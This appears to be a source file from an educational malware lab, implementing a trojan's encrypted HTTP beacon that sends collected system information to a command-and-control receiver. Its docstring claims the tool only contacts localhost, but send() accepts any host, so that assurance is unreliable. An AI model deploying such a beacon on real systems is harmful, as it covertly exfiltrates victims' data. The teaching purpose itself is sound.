"""
beacon.py — Encrypted HTTP beacon to the local receiver (educational).

Demonstrates how a trojan periodically phones home to a C2.  All traffic
goes to localhost only — this tool never communicates with external servers.

MITRE ATT&CK: T1071.001 — Application Layer Protocol: Web Protocols
"""

from __future__ import annotations

import json
import time
import uuid
from dataclasses import dataclass, asdict
from typing import Callable

from collector import SystemInfo, system_info_to_dict
from crypto import encrypt_dict


@dataclass
class BeaconPayload:
    session_id: str
    sequence:   int
    system:     dict
    message:    str
    timestamp:  str


def build_payload(
    info: SystemInfo,
    message: str,
    session_id: str,
    sequence: int,
    key: bytes,
    now_fn: Callable[[], str] = lambda: time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
) -> dict:
    """
    Build and encrypt a beacon payload.

    Returns a dict with ``{"session": ..., "data": <encrypted>}`` suitable
    for JSON-encoding and POSTing to the receiver.
    """
    payload = BeaconPayload(
        session_id=session_id,
        sequence=sequence,
        system=system_info_to_dict(info),
        message=message,
        timestamp=now_fn(),
    )
    encrypted = encrypt_dict(asdict(payload), key)
    return {
        "session": session_id,
        "seq":     sequence,
        "data":    encrypted,
    }


def send(
    host: str,
    port: int,
    payload: dict,
    http_post_fn: Callable | None = None,
) -> bool:
    """
    POST *payload* to ``http://host:port/beacon``.

    *http_post_fn* can be injected for testing — it receives (url, json_data)
    and should return a response-like object with a ``status_code`` attribute.
    If None, uses ``urllib.request``.
    """
    import urllib.request
    import urllib.error

    url = f"http://{host}:{port}/beacon"
    body = json.dumps(payload).encode()

    if http_post_fn is not None:
        resp = http_post_fn(url, payload)
        return getattr(resp, "status_code", 200) == 200

    try:
        req = urllib.request.Request(
            url, data=body,
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with urllib.request.urlopen(req, timeout=5) as resp:
            return resp.status == 200
    except (urllib.error.URLError, OSError):
        return False
